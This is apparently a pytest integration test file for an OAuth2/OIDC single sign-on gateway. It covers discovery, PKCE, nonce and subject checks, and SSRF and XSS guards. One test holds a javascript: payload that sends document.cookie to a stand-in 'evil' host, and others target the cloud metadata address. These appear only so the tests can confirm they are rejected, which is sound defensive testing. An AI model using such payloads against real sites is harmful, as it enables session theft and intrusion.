import base64
import hashlib
from dataclasses import replace
from datetime import datetime
from urllib.parse import parse_qs, quote, urlparse
from uuid import uuid4

import httpx
import oidc_provider_mock
import pytest

from identity_access_management_context.adapters.secondary import OAuth2SsoGateway, SsoUrlValidator
from identity_access_management_context.application.gateways import SsoGateway
from identity_access_management_context.domain.entities import SsoConfiguration
from identity_access_management_context.domain.exceptions import InvalidSsoCodeException, InvalidSsoSettingsException

VERIFIER = "integration-test-pkce-verifier-of-at-least-43-characters"
NONCE = "integration-test-nonce"


@pytest.fixture
def sso_test_data():
    """Test data for SSO integration tests"""
    return {
        "valid_code_123": {
            "sso_user_id": "azure_123456789",
            "email": "john.doe@example.com",
            "display_name": "John Doe",
            "provider": "azure",
        },
        "consistent_code_456": {
            "sso_user_id": "azure_987654321",
            "email": "jane.smith@company.com",
            "display_name": "Jane Smith",
            "provider": "azure",
        },
    }


@pytest.fixture(scope="session")
def oidc_server():
    """
    Start an OIDC provider mock server for testing.

    real OIDC endpoints for integration testing.
    """
    with oidc_provider_mock.run_server_in_thread() as server:
        issuer_url = f"http://localhost:{server.server_port}"
        yield {
            "issuer_url": issuer_url,
            "discovery_url": f"{issuer_url}/.well-known/openid-configuration",
            "server_port": server.server_port,
            "server": server,
            "client_id": "test-client",
            "client_secret": "test-secret",
            "redirect_uri": "http://localhost:8000/auth/sso/callback",
        }


@pytest.fixture
def oidc_test_user(oidc_server):
    """
    Create a test user in the OIDC provider mock.

    Returns user credentials that can be used for authentication.
    """
    user_data = {
        "sub": "testuser@example.com",
        "email": "testuser@example.com",
        "name": "Test User",
        "given_name": "Test",
        "family_name": "User",
    }

    # Register the user with the OIDC provider
    response = httpx.put(
        f"{oidc_server['issuer_url']}/users/{quote(user_data['sub'])}",
        json=user_data,
    )
    assert response.status_code == 204, f"Failed to create test user: {response.text}"

    return {
        "sub": user_data["sub"],
        "email": user_data["email"],
        "name": user_data["name"],
        "oidc_server": oidc_server,
    }


@pytest.fixture
def sso_gateway(oidc_server) -> OAuth2SsoGateway:
    """OAuth2 SSO Gateway configured to use the OIDC mock server."""
    gateway = OAuth2SsoGateway(
        redirect_uri=oidc_server["redirect_uri"],
        url_validator=SsoUrlValidator(allow_private_networks=True),
    )
    return gateway


@pytest.mark.asyncio
async def test_configure_sso_with_oidc_discovery(sso_gateway: SsoGateway, oidc_server):
    """Test that the OIDC discovery endpoint is accessible and returns valid configuration."""

    sso_discovery_result = await sso_gateway.validate_discovery(
        client_id=oidc_server["client_id"],
        client_secret=oidc_server["client_secret"],
        discovery_url=oidc_server["discovery_url"],
    )

    config = SsoConfiguration(
        client_id=oidc_server["client_id"],
        client_secret=f"encrypted({oidc_server['client_secret']})",
        discovery_url=oidc_server["discovery_url"],
        authorization_endpoint=sso_discovery_result.authorization_endpoint,
        token_endpoint=sso_discovery_result.token_endpoint,
        userinfo_endpoint=sso_discovery_result.userinfo_endpoint,
        jwks_uri=sso_discovery_result.jwks_uri,
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted=oidc_server["client_secret"],
    )

    auth_url = await sso_gateway.get_authorize_url(config, "state", VERIFIER, NONCE)

    assert auth_url


@pytest.mark.asyncio
async def test_complete_oauth2_flow(sso_gateway: SsoGateway, oidc_test_user):
    """Test complete OAuth2 flow: configure -> authorize -> callback -> token exchange."""

    oidc_server = oidc_test_user["oidc_server"]

    # Step 1: Configure SSO via OIDC discovery
    sso_discovery_result = await sso_gateway.validate_discovery(
        client_id=oidc_server["client_id"],
        client_secret=oidc_server["client_secret"],
        discovery_url=oidc_server["discovery_url"],
    )

    config = SsoConfiguration(
        client_id=oidc_server["client_id"],
        client_secret=f"encrypted({oidc_server['client_secret']})",
        discovery_url=oidc_server["discovery_url"],
        authorization_endpoint=sso_discovery_result.authorization_endpoint,
        token_endpoint=sso_discovery_result.token_endpoint,
        userinfo_endpoint=sso_discovery_result.userinfo_endpoint,
        jwks_uri=sso_discovery_result.jwks_uri,
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted=oidc_server["client_secret"],
    )

    # Step 2: Get authorization URL
    auth_url = await sso_gateway.get_authorize_url(config, "state", VERIFIER, NONCE)
    assert auth_url, "Authorization URL should be generated"

    # Step 3: Simulate user authorization by posting directly to the mock provider
    # This simulates what happens when a user fills out the login form
    response = httpx.post(
        auth_url,
        data={"sub": oidc_test_user["sub"]},
        follow_redirects=False,
    )

    # The mock provider should redirect with an authorization code
    assert response.status_code in [
        302,
        303,
    ], f"Expected redirect, got {response.status_code}"
    callback_url = response.headers.get("location")
    assert callback_url, "Should have a redirect location"

    # Step 4: Parse authorization code from callback URL
    parsed = urlparse(callback_url)
    query_params = parse_qs(parsed.query)
    auth_code = query_params.get("code", [None])[0]

    assert auth_code, f"Authorization code not found in callback URL: {callback_url}"

    # Step 5: Exchange authorization code for tokens and user info
    sso_user = await sso_gateway.validate_callback(config, auth_code, VERIFIER, NONCE)

    # Verify SSO user data
    assert sso_user.email == oidc_test_user["email"], (
        f"Email mismatch: expected {oidc_test_user['email']}, got {sso_user.email}"
    )
    assert sso_user.display_name is not None, "Display name should be set"
    assert sso_user.sso_user_id is not None, "SSO user ID should be set"
    assert sso_user.sso_provider is not None, "SSO provider should be set"


@pytest.mark.asyncio
async def test_oauth2_flow_with_invalid_code(sso_gateway: SsoGateway, oidc_server):
    """Test that invalid authorization code is rejected."""
    sso_discovery_result = await sso_gateway.validate_discovery(
        client_id=oidc_server["client_id"],
        client_secret=oidc_server["client_secret"],
        discovery_url=oidc_server["discovery_url"],
    )

    config = SsoConfiguration(
        client_id=oidc_server["client_id"],
        client_secret=f"encrypted({oidc_server['client_secret']})",
        discovery_url=oidc_server["discovery_url"],
        authorization_endpoint=sso_discovery_result.authorization_endpoint,
        token_endpoint=sso_discovery_result.token_endpoint,
        userinfo_endpoint=sso_discovery_result.userinfo_endpoint,
        jwks_uri=sso_discovery_result.jwks_uri,
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted=oidc_server["client_secret"],
    )
    with pytest.raises(Exception) as exc_info:
        await sso_gateway.validate_callback(config, "invalid-code-xyz123", VERIFIER, NONCE)

    # The exception should indicate authentication failure
    error_message = str(exc_info.value).lower()
    assert "invalid" in error_message or "fail" in error_message or "error" in error_message


@pytest.fixture
def strict_gateway() -> OAuth2SsoGateway:
    """Gateway with the production-default (strict) SSRF guard."""
    return OAuth2SsoGateway(redirect_uri="https://app.example.com/sso/callback")


def _internal_config(token_endpoint: str, userinfo_endpoint: str) -> SsoConfiguration:
    return SsoConfiguration(
        client_id="x",
        client_secret="encrypted(x)",
        discovery_url="https://idp.example.com/.well-known/openid-configuration",
        authorization_endpoint="https://idp.example.com/authorize",
        token_endpoint=token_endpoint,
        userinfo_endpoint=userinfo_endpoint,
        jwks_uri="https://idp.example.com/jwks",
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted="x",
    )


@pytest.mark.asyncio
async def test_should_reject_discovery_url_targeting_cloud_metadata(strict_gateway: OAuth2SsoGateway):
    with pytest.raises(InvalidSsoSettingsException) as exc_info:
        await strict_gateway.validate_discovery(
            client_id="x",
            client_secret="x",
            discovery_url="https://169.254.169.254/latest/meta-data/",
        )
    # No network detail must leak (blind SSRF oracle).
    assert "169.254" not in str(exc_info.value)


@pytest.mark.asyncio
async def test_should_reject_javascript_authorization_endpoint_in_authorize_url(strict_gateway: OAuth2SsoGateway):
    # A config poisoned before discovery-time validation existed must never yield a
    # `javascript:` URL from /auth/sso/url (stored XSS via window.location).
    payload = "javascript:fetch('//evil?c='+document.cookie)"
    config = SsoConfiguration(
        client_id="x",
        client_secret="encrypted(x)",
        discovery_url="https://idp.example.com/.well-known/openid-configuration",
        authorization_endpoint=payload,
        token_endpoint="https://idp.example.com/token",
        userinfo_endpoint="https://idp.example.com/userinfo",
        jwks_uri="https://idp.example.com/jwks",
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted="x",
    )
    with pytest.raises(InvalidSsoSettingsException) as exc_info:
        await strict_gateway.get_authorize_url(config, "state", VERIFIER, NONCE)
    assert "document.cookie" not in str(exc_info.value)


@pytest.mark.asyncio
async def test_should_reject_http_discovery_url_in_strict_mode(strict_gateway: OAuth2SsoGateway):
    with pytest.raises(InvalidSsoSettingsException):
        await strict_gateway.validate_discovery(
            client_id="x",
            client_secret="x",
            discovery_url="http://accounts.google.com/.well-known/openid_configuration",
        )


@pytest.mark.asyncio
async def test_should_reject_internal_token_endpoint_on_callback(strict_gateway: OAuth2SsoGateway):
    config = _internal_config(
        token_endpoint="http://127.0.0.1:5432/token",
        userinfo_endpoint="https://idp.example.com/userinfo",
    )
    with pytest.raises(InvalidSsoSettingsException):
        await strict_gateway.validate_callback(config, "any-code", VERIFIER, NONCE)


@pytest.mark.asyncio
async def test_oidc_discovery_with_invalid_url(sso_gateway: SsoGateway):
    """Test that invalid discovery URL fails gracefully."""
    with pytest.raises(InvalidSsoSettingsException):
        await sso_gateway.validate_discovery(
            client_id="test-client",
            client_secret="test-secret",
            discovery_url="https://invalid-domain-xyz123.com/.well-known/openid-configuration",
        )


@pytest.mark.asyncio
async def test_multiple_users_authentication(oidc_server, sso_gateway):
    """Test that multiple users can authenticate independently."""

    # Create two different users
    user1_data = {
        "sub": "alice@example.com",
        "email": "alice@example.com",
        "name": "Alice Smith",
    }
    user2_data = {
        "sub": "bob@example.com",
        "email": "bob@example.com",
        "name": "Bob Jones",
    }

    httpx.put(
        f"{oidc_server['issuer_url']}/users/{quote(user1_data['sub'])}",
        json=user1_data,
    )
    httpx.put(
        f"{oidc_server['issuer_url']}/users/{quote(user2_data['sub'])}",
        json=user2_data,
    )

    sso_discovery_result = await sso_gateway.validate_discovery(
        client_id=oidc_server["client_id"],
        client_secret=oidc_server["client_secret"],
        discovery_url=oidc_server["discovery_url"],
    )

    config = SsoConfiguration(
        client_id=oidc_server["client_id"],
        client_secret=f"encrypted({oidc_server['client_secret']})",
        discovery_url=oidc_server["discovery_url"],
        authorization_endpoint=sso_discovery_result.authorization_endpoint,
        token_endpoint=sso_discovery_result.token_endpoint,
        userinfo_endpoint=sso_discovery_result.userinfo_endpoint,
        jwks_uri=sso_discovery_result.jwks_uri,
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted=oidc_server["client_secret"],
    )

    # Authenticate as user1
    auth_url1 = await sso_gateway.get_authorize_url(config, "state", VERIFIER, NONCE)
    response1 = httpx.post(auth_url1, data={"sub": user1_data["sub"]}, follow_redirects=False)
    callback_url1 = response1.headers.get("location")
    code1 = parse_qs(urlparse(callback_url1).query).get("code", [None])[0]
    sso_user1 = await sso_gateway.validate_callback(config, code1, VERIFIER, NONCE)

    assert sso_user1.email == user1_data["email"]
    assert sso_user1.display_name == user1_data["name"]

    # Authenticate as user2
    auth_url2 = await sso_gateway.get_authorize_url(config, "state", VERIFIER, NONCE)
    response2 = httpx.post(auth_url2, data={"sub": user2_data["sub"]}, follow_redirects=False)
    callback_url2 = response2.headers.get("location")
    code2 = parse_qs(urlparse(callback_url2).query).get("code", [None])[0]
    sso_user2 = await sso_gateway.validate_callback(config, code2, VERIFIER, NONCE)

    assert sso_user2.email == user2_data["email"]
    assert sso_user2.display_name == user2_data["name"]

    # Verify they're different users
    assert sso_user1.email != sso_user2.email


async def _configured(sso_gateway: OAuth2SsoGateway, oidc_server) -> SsoConfiguration:
    discovery = await sso_gateway.validate_discovery(
        client_id=oidc_server["client_id"],
        client_secret=oidc_server["client_secret"],
        discovery_url=oidc_server["discovery_url"],
    )
    return SsoConfiguration(
        client_id=oidc_server["client_id"],
        client_secret=f"encrypted({oidc_server['client_secret']})",
        discovery_url=oidc_server["discovery_url"],
        authorization_endpoint=discovery.authorization_endpoint,
        token_endpoint=discovery.token_endpoint,
        userinfo_endpoint=discovery.userinfo_endpoint,
        jwks_uri=discovery.jwks_uri,
        updated_at=datetime.fromtimestamp(0),
        client_secret_decrypted=oidc_server["client_secret"],
    )


async def _log_in(sso_gateway: OAuth2SsoGateway, oidc_server, claims: dict):
    sub = f"{uuid4()}@example.com"
    put = httpx.put(f"{oidc_server['issuer_url']}/users/{quote(sub)}", json={"email": sub, "name": "U", **claims})
    assert put.status_code == 204, put.text
    config = await _configured(sso_gateway, oidc_server)
    authorized = httpx.post(
        await sso_gateway.get_authorize_url(config, "state", VERIFIER, NONCE), data={"sub": sub}, follow_redirects=False
    )
    code = parse_qs(urlparse(authorized.headers["location"]).query)["code"][0]
    return await sso_gateway.validate_callback(config, code, VERIFIER, NONCE)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("claims", "expected"), [({"email_verified": True}, True), ({"email_verified": False}, False), ({}, None)]
)
async def test_the_provider_s_email_verification_is_read_from_its_user_info(sso_gateway, oidc_server, claims, expected):
    assert (await _log_in(sso_gateway, oidc_server, claims)).email_verified is expected


@pytest.mark.asyncio
async def test_a_provider_that_does_not_list_the_claim_does_not_publish_it(sso_gateway, oidc_server):
    """The mock's discovery document has no claims_supported, as Entra ID lists no email_verified."""
    assert await sso_gateway.publishes_email_verified(await _configured(sso_gateway, oidc_server)) is False


class _ServedDiscovery:
    def __init__(self) -> None:
        self.response = httpx.Response(200, json={})
        self.requests: list[httpx.Request] = []


@pytest.fixture
def discovery(monkeypatch) -> _ServedDiscovery:
    """Answers every outbound request of the gateway with `discovery.response`."""
    served = _ServedDiscovery()
    real_client = httpx.AsyncClient

    def handler(request: httpx.Request) -> httpx.Response:
        served.requests.append(request)
        return served.response

    monkeypatch.setattr(
        httpx, "AsyncClient", lambda **kwargs: real_client(transport=httpx.MockTransport(handler), **kwargs)
    )
    return served


_CONFIG = _internal_config("https://idp.example.com/token", "https://idp.example.com/userinfo")


@pytest.mark.asyncio
async def test_a_provider_that_lists_the_claim_publishes_it(sso_gateway, discovery):
    discovery.response = httpx.Response(200, json={"claims_supported": ["sub", "email_verified"]})

    assert await sso_gateway.publishes_email_verified(_CONFIG) is True


@pytest.mark.asyncio
async def test_an_unreachable_discovery_document_fails_the_login(sso_gateway, discovery):
    discovery.response = httpx.Response(503)

    with pytest.raises(InvalidSsoCodeException):
        await sso_gateway.publishes_email_verified(_CONFIG)


@pytest.mark.asyncio
async def test_a_disallowed_discovery_url_is_refused_before_any_request(strict_gateway, discovery):
    config = replace(_CONFIG, discovery_url="https://169.254.169.254/latest/meta-data/")

    with pytest.raises(InvalidSsoSettingsException):
        await strict_gateway.publishes_email_verified(config)
    assert discovery.requests == []


async def _authorize(sso_gateway: OAuth2SsoGateway, oidc_server, nonce: str = NONCE) -> tuple[SsoConfiguration, str]:
    """Log `oidc-user@example.com` in at the mock and return the configuration and the code."""
    sub = "oidc-user@example.com"
    put = httpx.put(f"{oidc_server['issuer_url']}/users/{quote(sub)}", json={"email": sub, "name": "U"})
    assert put.status_code == 204, put.text
    config = await _configured(sso_gateway, oidc_server)
    url = await sso_gateway.get_authorize_url(config, "state", VERIFIER, nonce)
    authorized = httpx.post(url, data={"sub": sub}, follow_redirects=False)
    return config, parse_qs(urlparse(authorized.headers["location"]).query)["code"][0]


@pytest.mark.asyncio
async def test_the_authorization_url_carries_the_pkce_challenge_and_the_nonce(sso_gateway, oidc_server):
    config = await _configured(sso_gateway, oidc_server)

    url = await sso_gateway.get_authorize_url(config, "state", VERIFIER, NONCE)
    query = parse_qs(urlparse(url).query)

    challenge = base64.urlsafe_b64encode(hashlib.sha256(VERIFIER.encode()).digest()).rstrip(b"=").decode()
    assert query["code_challenge"] == [challenge]
    assert query["code_challenge_method"] == ["S256"]
    assert query["nonce"] == [NONCE]
    assert VERIFIER not in url


@pytest.mark.asyncio
async def test_the_code_exchange_sends_the_pkce_verifier(sso_gateway, oidc_server, monkeypatch):
    config, code = await _authorize(sso_gateway, oidc_server)
    token_requests: list[httpx.Request] = []
    make_client = sso_gateway._get_oauth_client

    def recording_client(config: SsoConfiguration):
        client = make_client(config)

        async def record(request: httpx.Request) -> None:
            if str(request.url) == config.token_endpoint:
                token_requests.append(request)

        client.event_hooks["request"].append(record)
        return client

    monkeypatch.setattr(sso_gateway, "_get_oauth_client", recording_client)

    await sso_gateway.validate_callback(config, code, VERIFIER, NONCE)

    assert [parse_qs(request.content.decode())["code_verifier"] for request in token_requests] == [[VERIFIER]]


@pytest.mark.asyncio
async def test_an_id_token_for_another_login_s_nonce_is_refused(sso_gateway, oidc_server):
    config, code = await _authorize(sso_gateway, oidc_server, nonce="the-nonce-of-another-browser")

    with pytest.raises(InvalidSsoCodeException):
        await sso_gateway.validate_callback(config, code, VERIFIER, NONCE)


@pytest.mark.asyncio
async def test_user_info_about_another_subject_than_the_id_token_is_refused(sso_gateway, oidc_server, monkeypatch):
    config, code = await _authorize(sso_gateway, oidc_server)
    real_client = httpx.AsyncClient
    someone_else = httpx.MockTransport(
        lambda request: httpx.Response(200, json={"sub": "someone-else", "email": "eve@example.com"})
    )
    # Only the user info request goes through httpx.AsyncClient; the code exchange uses Authlib's client.
    monkeypatch.setattr(httpx, "AsyncClient", lambda **kwargs: real_client(transport=someone_else, **kwargs))

    with pytest.raises(InvalidSsoCodeException):
        await sso_gateway.validate_callback(config, code, VERIFIER, NONCE)
